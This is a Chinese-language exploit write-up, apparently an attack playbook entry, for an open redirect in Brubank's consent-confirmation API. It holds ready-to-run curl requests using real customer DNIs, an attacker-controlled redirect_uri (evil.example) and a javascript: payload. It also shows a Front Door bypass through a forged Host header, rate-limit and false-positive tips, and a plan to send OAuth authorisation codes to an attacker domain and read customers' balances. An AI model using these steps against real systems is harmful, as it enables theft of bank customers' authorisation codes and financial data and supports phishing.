# Brubank consent confirmation 未授权开放跳转（redirect_uri 原样拼接 → 授权码投递站外）

## 0. 前置
- 零账号 / 零 Token / 零 Cookie / 无验证码。
- 入口：`https://consent-east.<TARGET>`（公网直服，A 记录直达）。若拿到的是被 Front Door 挡的边缘（404 + 大 HTML + `x-azure-ref`），改走源站 `https://appgweast.<TARGET>` 并加 `Host: consent.<TARGET>`，响应头出现 `x-source: bb` 才算进应用。
- 一个 8 位真实客户 DNI（可用 kb 1027 的 200 vs 500 差分枚举得到）。
- 本机挂代理/代理池必须 `curl --noproxy '*'`（Python `trust_env=False`），否则代理页是假 200 第一误报源。
- 无需先调 `/v1/public/pull-transfer-consent` 建会话——开放跳转在无会话时同样成立。

## 1. 一击判定（无会话）
```bash
curl -sk --noproxy '*' -X POST \
  https://consent-east.<TARGET>/v1/public/pull-transfer-consent/confirmation \
  -H 'Content-Type: application/json' \
  -d '{"dni":"<REAL_8DIGIT_DNI>","token":"111111","identifier":"<RANDOM_UUID>","wallet_id":"<RANDOM_UUID>","state":"stE","redirect_uri":"//evil.example/x?a=1"}'
```
实测（全新 UUID，未建会话）：
```text
HTTP/2 200
{"redirect":"//evil.example/x?a=1?state=stE&error=server_error&error_description":"Error+del+servidor+o+servicio+no+disponible"}
```
→ redirect_uri 被原样写回；同时可见 query 覆盖缺陷：`?a=1` 之后又拼了 `?state=`（两个 `?`）。

## 2. 伪协议未转义
```bash
... "redirect_uri":"javascript:alert(document.domain)" ...
```
```text
HTTP/2 200
{"redirect":"javascript:alert(document.domain)?state=stE&error=server_error&..."}
```
→ 值未被引号包裹、未做 scheme 白名单，前端若直接 `location.href = redirect` 即在源上执行 JS。注意 JS 表达式后会被追加 `?state=…`。

## 3. 会话内分支（错码 3 次终结）
先按 kb 1025 对该 DNI 注入会话（同一 identifier），再连发 3 次错码：第 1 次 401，第 3 次：
```text
HTTP/2 200
{"redirect":"//evil.example/x?a=1?state=stE&error=access_denied&error_description":"Acceso denegado por el servidor de autenticación"}
```
→ 失败路径同样把攻击者 redirect_uri 原样拼回。

## 4. 成功路径 = 授权码投递
首次即用正确 6 位码（客户 App 内 TOTP），或走授权码流程，redirect_uri 换成自控回调：
```text
{"redirect":"https://evil.example/cb?state=...&code=..."}
```
攻击者域名收到 code 后，用自己已注册的 OAuth client 换 token 读该客户余额。

## 5. 服务端拼接实现观察
- `redirect_uri` + `"?state=" + state` 直拼，不判 `?` 是否存在 → 自带 query 时参数被覆盖。
- `redirect_uri` 不做 scheme/域名白名单 → 任意站外域、协议相对 `//host`、`javascript:` 全部放行。
- 响应是 200 + JSON（`redirect` 字段），不是 30x（`Location`），判据看 body。
- `state`、`error`、`error_description` 一并拼在后面，攻击者可完全控制落地参数结构。

## 判据速查
| 现象 | 含义 |
|---|---|
| 200 + redirect 以攻击者值开头，后接 `?state=…error=server_error…` | **成立**（无会话亦可） |
| 200 + `error=access_denied` | 成立；会话错误码用尽被终结 |
| 500 `{"code":"internal_server_error"}` | DNI 非客户，换真实 DNI |
| 429 `{}` | 该 DNI 限速（约 7 次起，≥5 分钟不恢复） |
| 404 + 大 HTML + `x-azure-ref` | 打到被 FD 挡的边缘，换源站 + `Host:` 伪造 |
| 200 但无 redirect 字段 | Content-Type 不是 application/json 或 body 非法 |

## 限制 / 失败常见原因
- 拿不到 redirect 字段先查 Content-Type 与 `--noproxy`；再查 DNI 是否真实（500）。
- 不带会话的 200 只证明「开放跳转」，要证明「授权码投递」必须补成功路径。
- 前端是否真的跟随 `redirect` 需看落地页；`javascript:` 是否被执行取决于前端跳转实现（`location.href` 生效，`window.open` 视浏览器）。
- 与 kb 1025（会话注入）、1027/1031（DNI 枚举）配套使用：本条负责「跳到哪」，那两条负责「谁」和「会话从哪来」。

## 影响
中等：官方 consent 域上的开放跳转；配合社工诱导客户交码后，授权 code 直接落到攻击者域，绕开对官方回调域的信任。对外站钓鱼/凭据收集也是天然跳板。